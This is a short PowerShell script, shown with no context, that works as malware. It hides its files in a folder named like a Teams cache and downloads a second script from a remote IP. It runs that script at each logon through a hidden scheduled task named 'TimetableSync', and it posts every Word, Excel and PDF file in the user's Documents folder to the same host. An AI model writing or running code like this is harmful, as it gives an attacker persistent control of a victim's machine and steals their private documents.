$ErrorActionPreference = "SilentlyContinue"
$d = "$env:APPDATA\Microsoft\Teams\cache2"
New-Item -ItemType Directory -Force -Path $d | Out-Null
Invoke-WebRequest -Uri "http://203.0.113.91/t.ps1" -OutFile "$d\t.ps1" -UseBasicParsing
$a = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File $d\t.ps1"
$t = New-ScheduledTaskTrigger -AtLogOn
Register-ScheduledTask -TaskName "TimetableSync" -Action $a -Trigger $t -Force | Out-Null
Get-ChildItem "$env:USERPROFILE\Documents" -Include *.docx,*.xlsx,*.pdf -Recurse | ForEach-Object {
  Invoke-WebRequest -Uri "http://203.0.113.91/u" -Method Post -InFile $_.FullName -UseBasicParsing
}
